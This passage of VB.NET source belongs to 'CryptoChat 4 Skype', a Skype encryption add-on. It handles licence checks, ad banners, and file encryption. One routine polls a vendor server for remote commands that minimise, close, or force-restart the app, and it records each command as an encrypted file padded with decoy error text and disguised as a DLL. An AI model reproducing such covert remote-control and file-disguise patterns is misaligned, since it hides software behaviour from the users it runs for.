                    If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                        MsgBox("For Crypt a file, You cannot select a Skype-Out contacts !!!", MsgBoxStyle.Information)
                        Exit Sub

                    End If


                End If

            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then




                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)


                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub



                ElseIf risposta = "VERSIONE_DISMESSA" Then


                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub


                    ' qui il webservice ha risposto FALSE per cui ha dato un 
                    ' errore
                Else


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    'SE RISPONDE FALSE L'ACCOUNT HA DATO UN ERRORE

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If





                ' IL SERVER WEB E' GIU PER CUI FA FUNZIONARE
                ' UGUALMENTE LE CRYPTO UTILITIES ....
            Else



                ' va avanti senza fare il controllo delle licenze


            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            '.........






        Catch ex As Exception

        End Try
        '********************
        


    End Sub

    Private Sub UnzipAFileAndDecryptToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles UnzipAFileAndDecryptToolStripMenuItem.Click


        Try



            ' rivisualizza crypto per fare vedere pubblicità
            Me.WindowState = FormWindowState.Normal

            Me.Show()
            Me.Refresh()


            ' cursore CLESSIDRA
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            If IsWebAccessible() = True Then


                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then


                    '********************
                    'setta address URL del banner corrispondente
                    ' alla pagina della CRYPTO  UTILITIES
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_CRYPTAFILE.html"


                Else


                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"

                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                End If

               
                ' lancia il browser
                wbBanner.Navigate(New Uri(address))


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Else

                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))
                wbBanner.Refresh()


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End If





            '' rivisualizza crypto per fare vedere pubblicità
            'Me.WindowState = FormWindowState.Normal

            'Me.Show()







            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                MsgBox("For Crypt a file, You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)
                Exit Sub


            Else


                ' SE HO SELEZIONATO UN CONTATTO CONTROLLA CHE ESISTA
                ' LA CHIAVE
                '***********************************************

                ' SE L'ICONA DELLA CHIAVE E' ABILITATA VUOL
                ' DIRE CHE NON ESISTE CHIAVE PER CUI .....
                If tsbGeneratePK.Enabled = True Then


                    MsgBox("For Crypt a file, You MUST generate a Random Key for the selected contact !!!", MsgBoxStyle.Information)
                    Exit Sub


                    ' se la chiave è DISABILITATA
                Else


                    ' QUI DEVE VALUTARE SE E' UN CONTATTO SKYPE OUT
                    '*******************************************
                    If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                        MsgBox("For Crypt a file, You cannot select a Skype-Out contacts !!!", MsgBoxStyle.Information)
                        Exit Sub

                    End If


                End If

            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then




                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)


                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub



                ElseIf risposta = "VERSIONE_DISMESSA" Then


                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub


                    ' qui il webservice ha risposto FALSE per cui ha dato un 
                    ' errore
                Else


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    'SE RISPONDE FALSE L'ACCOUNT HA DATO UN ERRORE

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If





                ' IL SERVER WEB E' GIU PER CUI FA FUNZIONARE
                ' UGUALMENTE LE CRYPTO UTILITIES ....
            Else



                ' va avanti senza fare il controllo delle licenze


            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            '.......


        Catch ex As Exception

        End Try
        

    End Sub

    Private Sub CryptAFileAnsSendAFriendToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles CryptAFileAnsSendAFriendToolStripMenuItem.Click


        CryptAFileAndSendAFriendToolStripMenuItem_Click(Me, e)

    End Sub

    Private Sub DecryptAFileToolStripMenuItem1_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles DecryptAFileToolStripMenuItem1.Click

        DecryptAFileToolStripMenuItem_Click(Me, e)


    End Sub

    Private Sub TimerCancellaInvio_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerCancellaInvio.Elapsed

        ' QUESTO TIMER PERMETTE DI CANCELLARE
        ' IL CAMPO TESTO SE BATTO INVIO SENZA
        ' AVERE SCRITTO NULLA
        '*************************************
        TimerCancellaInvio.Stop()

        txtSendMessage.Focus()

        txtSendMessage.Clear()
 


    End Sub

    Private Sub BWCrypta_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWCrypta.DoWork



        Try


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor


            Dim risposta1 As String


            ' LANCIA LA FUNZIONE CHE CRYPTA IL FILE NELLA DIR SCELTA
            ' DALL'UTENTE DOVE C'è IL FILE DA CRYPTARE
            '***************************************************
            risposta1 = CryptaFile(PathENomeFileDaCryptare, NomefileUtente)


            If risposta1 <> "OK" Then

                MsgBox(risposta1, MsgBoxStyle.Critical)


                ' RIABILITO I MENU DEL CRYPTA FILE
                CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
                CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True



                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default

                Exit Sub

            End If



            ' lo togliamo perche' perde il focus...cazzo !!!
            '*************************************************
            '' MESSAGGIO A UTENTE
            'MsgBox("The file as been crypted successfully !!!", MsgBoxStyle.Information)



            ' QUESTA NON SERVE PIU: INVIO AL CONTATTO SELEZIONATO !!!
            '*****************************************************
            ' QUI LANCIA LA SENDFILEFRIEND PER INVIARE
            ' IL FILE CRYPTATO AL DESTINATARIO.....
            '***********************************************
            'SendFileFriends.Show()


            m_skype.Client.Focus()


            m_skype.Client.OpenFileTransferDialog( _
            SkypeUserSelected, _
            NomeDirUtente)

            ' RIABILITO I MENU DEL CRYPTA FILE
            CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
            CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




        Catch ex As Exception


            ' RIABILITO I MENU DEL CRYPTA FILE
            CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
            CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



        End Try
    End Sub

    Private Sub BWDecrypta_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWDecrypta.DoWork




        Try

            ' cursore di default
            Cursor = Cursors.WaitCursor

            TabControlCryptoChat.SelectedTab.Cursor = Cursors.WaitCursor



            Dim risposta1 As String


            ' LANCIA LA FUNZIONE CHE CRYPTA IL FILE NELLA DIR SCELTA
            ' DALL'UTENTE DOVE C'è IL FILE DA CRYPTARE
            '***************************************************
            risposta1 = DecryptaFile(PathENomeFileDaDecryptare, NomefileUtente)


            If risposta1 <> "OK" Then

                MsgBox(risposta1, MsgBoxStyle.Critical)

                ' RIABILITO I MENU DEL DECRYPTA FILE
                DecryptAFileToolStripMenuItem.Enabled = True
                DecryptAFileToolStripMenuItem1.Enabled = True


                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default


                Exit Sub

            End If


            MsgBox("The file as been decrypted successfully !!!", MsgBoxStyle.Information)


            ' RIABILITO I MENU DEL DECRYPTA FILE
            DecryptAFileToolStripMenuItem.Enabled = True
            DecryptAFileToolStripMenuItem1.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




        Catch ex As Exception



            ' RIABILITO I MENU DEL DECRYPTA FILE
            DecryptAFileToolStripMenuItem.Enabled = True
            DecryptAFileToolStripMenuItem1.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




        End Try




    End Sub

    Private Sub OpenMyCryptoChat4SkypeTmpDirectoryToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OpenMyCryptoChat4SkypeTmpDirectoryToolStripMenuItem.Click


        ' APRE LA CARTELLA TMP DOVE CI SONO I FILE
        ' CHE VENGONO CREATI DA CRYPTO....
        '********************************************
        Try

            Process.Start("explorer.exe", PathApplication & "\tmp\")

        Catch ex As Exception

        End Try



    End Sub

    Private Sub OpenTMPFolderOfCRYPTOUtilitiesToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OpenTMPFolderOfCRYPTOUtilitiesToolStripMenuItem.Click


        ' APRE LA CARTELLA TMP DOVE CI SONO I FILE
        ' CHE VENGONO CREATI DA CRYPTO....
        '********************************************
        Try

            Process.Start("explorer.exe", PathApplication & "\tmp\")

        Catch ex As Exception

        End Try




    End Sub

   
    Private Sub BWLampeggioLinkRiavvio_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWLampeggioLinkRiavvio.DoWork


        Dim n As Integer


        ' LAMPEGGIA 10000 VOLTE ...POI SI FERMA
        '***************************************
        For n = 1 To 10000


            If lnkRestart.LinkColor = Color.Red Then

                lnkRestart.LinkColor = Color.Blue

            Else

                lnkRestart.LinkColor = Color.Red


            End If

            ' RALLENTA DI N MILLISECONDI
            Threading.Thread.Sleep(500)



        Next

 

    End Sub

    Private Sub BWComandiRemoti_DoWork(ByVal sender As Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWComandiRemoti.DoWork


        Try


            ' RITARDA DI QUALCHE SECONDO 
            Threading.Thread.Sleep(3500)



            ' CONTROLLA COMANDI REMOTI TRAMITE DLL WEBSERVICES
            '*************************************************
            Dim mywsComandiRemoti As New _
            LFWebServices.LFSoftwareMonitorComandiRemoti.SoftwareComandiRemoti

            Dim resultDS As Data.DataSet


            resultDS = mywsComandiRemoti.RecuperaComandoRemoto( _
            "<REMOVED: historic code>", _
            "LFCryptoChat4Skype", _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)


            ' SE NON CI SONO COMANDI REMOTI, NON FA
            ' NULLA E FERMA IL BW
            '************************************
            If resultDS Is Nothing Then


                BWComandiRemoti.CancelAsync()

                Exit Sub


            End If




            ' SE CI SONO COMANDI REMOTI (ON):
            '
            ' 1) CONTROLLA SE ESISTE LA DIR SYSTEM>DLL NELLA
            ' DIR DELLE CHIAVI: SE NON ESISTE LA CREA;
            '****************************************
            ' crea la dir del programma dove andranno scritti i files di configurazione
            '**************************************************************************
            Try
                MkDir(PathApplication & "\System\Dll")
            Catch ex As Exception
            End Try



            ' 2) ITERA TRA I RECORD DEL DATASET DI RITORNO:
            ' PER OGNI RECORD DEL DATASET COMANDI, SE IL FILE NON ESISTE
            ' CREA UN GUID, LO CRYPTA, SALVA IL FILE .DLL E 
            ' VALUTA LA VAR BANNER ABILITATI: 
            '
            ' SE INVECE IL FILE ESISTE PASSA AL COMANDO SUCCESSIVO  
            ' 
            '**************************************************
            Dim NumeroRiga As Integer


            ' CICLA NEL DATASET ....
            '*************************
            For NumeroRiga = 0 To resultDS.Tables(0).Rows.Count - 1



                Dim FileIDCOMANDO As New FileInfo( _
                PathApplication & "\System\Dll\" & _
                resultDS.Tables(0).Rows(NumeroRiga).Item("ID_Comando") & ".dll")

 
                ' SE IL FILE COMANDO ESISTE (E' GIA'
                ' STATO CREATO PER CUI IL COMANDO E' GIA'
                ' STATO ESEGUITO)
                '***************************************
                If FileIDCOMANDO.Exists Then



                    ' NON FA NULLA (I COMANDI VENGONO ESEGUITI
                    ' SOLO UNA VOLTA !!!
                    ' ED ESCE ....
                    '******************************
                    BWComandiRemoti.CancelAsync()
                    Exit Sub




                    ' SE NON ESISTE LO CREA....
                Else



                    ' QUI BISOGNA DIFFERENZIARE SE CRYPTO E'
                    ' IN PRIMO START OPPURE SE E' GIA' PARTITO
                    '(IL COMANDO DEVE FUNZIONARE SOLO SE E'
                    ' GIA' PARTITO E NON IN PRIMO START)
                    '****************************************
                    '
                    ' USA LA VAR PrimoAvvio CHE AL 
                    ' PRIMO AVVIO E' TRUE
                    '****************************************

                    ' DIMENSIONA LA VAR COMANDO REMOTO
                    '********************************
                    Dim ComandoRemoto = _
                    resultDS.Tables(0).Rows(NumeroRiga).Item("Comando")



                    ' SE IL COMANDO REMOTO E' "CryptoShutDownRestart()" 
                    ' DEVE VALUTARE SE SIAMO AL PRIMO AVVIO....
                    '********************************************
                    If ComandoRemoto = "CryptoShutDownRestart()" Then

                        ' SE SIAMO AL PRIMO AVVIO...
                        '******************************
                        If PrimoAvvio = True Then


                            ' NON CREA IL FILE ....



                            ' SE NON SIAMO AL PRIMO AVVIO...
                            '******************************
                        Else


                            ' CREA IL FILE
                            '****************

                            Dim myGUID As String = Guid.NewGuid.ToString
                            Dim FDato(3) As String

                            ' scrive il file criptato
                            '*****************************************
                            FDato(0) = "Cripted by Luca Formica SOFTANDARTS GENOVA"
                            FDato(1) = "Questo è trash...Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:"
                            FDato(2) = myGUID
                            FDato(3) = "Altro trash...13 Oct 2002 17:47:24 +0200: Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 17:48:57 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:48:57 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 22:10:10 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso."



                            '**************************************************************
                            ' BLOCCO CHE CRIPTA STRINGA IN FILE
                            '**************************************************************
                            Dim msg As String
                            Dim strModificata As String
                            Dim n As Integer

                            For n% = 0 To FDato.Length - 1
                                strModificata = strModificata & FDato(n%) & Chr(13) & Chr(10)
                            Next n%

                            ' CRYPTA IL FILE E LO SALVA SU DISCO NELLA DIR
                            ' DELLE CHIAVI IN SYSTEM/DLL, CHIAMANDOLO CON IL 
                            ' NOME = IDCOMANDO (FINTA DLL)
                            '***********************************************
                            msg = objLFCrypto.EncryptFile( _
                            strModificata, _
                            PathApplication & "\System\Dll\" & _
                            resultDS.Tables(0).Rows(NumeroRiga).Item("ID_Comando") & ".dll", _
                            "<REMOVED: historic code>")

                            If msg <> "OK" Then
                                MsgBox(msg)
                            End If

                        End If


                        ' SE ABBIAMO UN QUALSIASI ALTRO COMANDO REMOTO ..
                        '************************************************
                    Else


                        ' CREA IL FILE SEMPRE (ANCHE AL PRIMO AVVIO)
                        '*******************************************
                        Dim myGUID As String = Guid.NewGuid.ToString
                        Dim FDato(3) As String

                        ' scrive il file criptato
                        '*****************************************
                        FDato(0) = "Cripted by Luca Formica SOFTANDARTS GENOVA"
                        FDato(1) = "Questo è trash...Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:"
                        FDato(2) = myGUID
                        FDato(3) = "Altro trash...13 Oct 2002 17:47:24 +0200: Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 17:48:57 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:48:57 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 22:10:10 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso."



                        '**************************************************************
                        ' BLOCCO CHE CRIPTA STRINGA IN FILE
                        '**************************************************************
                        Dim msg As String
                        Dim strModificata As String
                        Dim n As Integer

                        For n% = 0 To FDato.Length - 1
                            strModificata = strModificata & FDato(n%) & Chr(13) & Chr(10)
                        Next n%

                        ' CRYPTA IL FILE E LO SALVA SU DISCO NELLA DIR
                        ' DELLE CHIAVI IN SYSTEM/DLL, CHIAMANDOLO CON IL 
                        ' NOME = IDCOMANDO (FINTA DLL)
                        '***********************************************
                        msg = objLFCrypto.EncryptFile( _
                        strModificata, _
                        PathApplication & "\System\Dll\" & _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("ID_Comando") & ".dll", _
                        "<REMOVED: historic code>")

                        If msg <> "OK" Then
                            MsgBox(msg)
                        End If




                    End If







                    ' ESEGUE IL COMANDO REMOTO
                    '**************************

                    ' COMANDO: CryptoIcona()
                    '*************************
                    If ComandoRemoto = "CryptoIcona()" Then


                        ' porta a icona crypto 
                        Me.WindowState = FormWindowState.Minimized



                        ' COMANDO: CryptoSysTray()
                        '*************************
                    ElseIf ComandoRemoto = "CryptoSysTray()" Then


                        ' chiude su sytem tray crypto 
                        Me.Close()



                        ' COMANDO: CryptoShutDownRestart()
                        '*********************************
                    ElseIf ComandoRemoto = "CryptoShutDownRestart()" Then


                        'MsgBox(PrimoAvvio)

                        ' QUI BISOGNA DIFFERENZIARE SE CRYPTO E'
                        ' IN PRIMO START OPPURE SE E' GIA' PARTITO
                        '(IL COMANDO DEVE FUNZIONARE SOLO SE E'
                        ' GIA' PARTITO E NON IN PRIMO START)
                        '****************************************
                        '
                        ' USA LA VAR PrimoAvvio CHE AL 
                        ' PRIMO AVVIO E' TRUE
                        '****************************************
                        If PrimoAvvio = False Then



                            Try

                                ' blocca tutti i task separati
                                BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                                BWLoginWebServices.CancelAsync()

                                'BWCopiaServerNuoveChiavi.CancelAsync()

                                BWEsce.CancelAsync()

                            Catch ex As Exception

                            End Try


                            Me.Visible = False
                            NotifyIcon1.Visible = False


                            Try


                                Call Esce()


                                ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                                '*********************************************
                                m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                                m_skype = Nothing
                                userLogged = Nothing

                                AxSkypeContactList1.Dispose()

                                Try
                                    Shell(Application.StartupPath & _
                                    "\LFCryptoChat4SkypePM.exe", _
                                    AppWinStyle.NormalFocus, False)

                                Catch ex As Exception

                                End Try

                                ' forza il garbage collettor
                                System.GC.Collect()



                                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                                '*********************************************
                                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                                '*********************************************
                                Try
                                    Dim processes() As System.Diagnostics.Process = _
                                    System.Diagnostics.Process.GetProcessesByName( _
                                    "LFCryptoChat4Skype")

                                    ' ammazzo il processo
                                    processes(0).Kill()

                                Catch ex As Exception
                                    MsgBox(ex.ToString)
                                End Try


                            Catch ex As Exception


                                ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                                '*********************************************
                                m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                                m_skype = Nothing
                                userLogged = Nothing

                                AxSkypeContactList1.Dispose()

                                Try
                                    Shell(Application.StartupPath & _
                                    "\LFCryptoChat4SkypePM.exe", _
                                    AppWinStyle.NormalFocus, False)

                                Catch ex1 As Exception

                                End Try

                                ' forza il garbage collettor
                                System.GC.Collect()



                                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                                '*********************************************
                                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                                '*********************************************
                                Try
                                    Dim processes() As System.Diagnostics.Process = _
                                    System.Diagnostics.Process.GetProcessesByName( _
                                    "LFCryptoChat4Skype")

                                    ' ammazzo il processo
                                    processes(0).Kill()

                                Catch ex1 As Exception
                                    MsgBox(ex.ToString)
                                End Try


                            End Try


                        End If


                        ' COMANDO: CryptoFocus()
                        '*************************
                    ElseIf ComandoRemoto = "CryptoFocus()" Then



                        ' rivisualizza crypto 
                        Me.WindowState = FormWindowState.Normal
                        Me.Show()
                        Me.Focus()

                        ' se il timer refresh banner è spento
                        ' lo accende...
                        If TimerRefreshBanner.Enabled = False Then

                            TimerRefreshBanner.Start()

                        End If




                        ' (PUBBLICITARIO): VALUTA VAR BANNER
                        '
                        ' COMANDO: CryptoFocusNews()
                        '*************************
                    ElseIf (ComandoRemoto = "CryptoFocusNews()") And _
                    BannerAbilitati = "TRUE" Then




                        ' QUI METTIAMO IN VAR GLOBALI IL TITOLO
                        ' DELLA FINESTRA DELLE NEWS E IL LINK
                        ' PRESO DAL RECORD CORRENTE
                        '(SERVONO PER PARAMETRIZ LA FORM "NEWS"
                        '***************************************
                        TitoloPopup = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("TitoloPopup")

                        LinkPopup = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("LinkPopup")



                        ' LANCIA IL TIMER CHE APRIRA' LE NEWS
                        ' E VISUALIZZA LA FIN DI CRYPTO
                        TimerApreCryptoENews.Start()






                        '(PUBBLICITARIO): VALUTA VAR BANNER
                        ' COMANDO: CryptoNews()
                        '*************************
                    ElseIf (ComandoRemoto = "CryptoNews()") And _
                    BannerAbilitati = "TRUE" Then



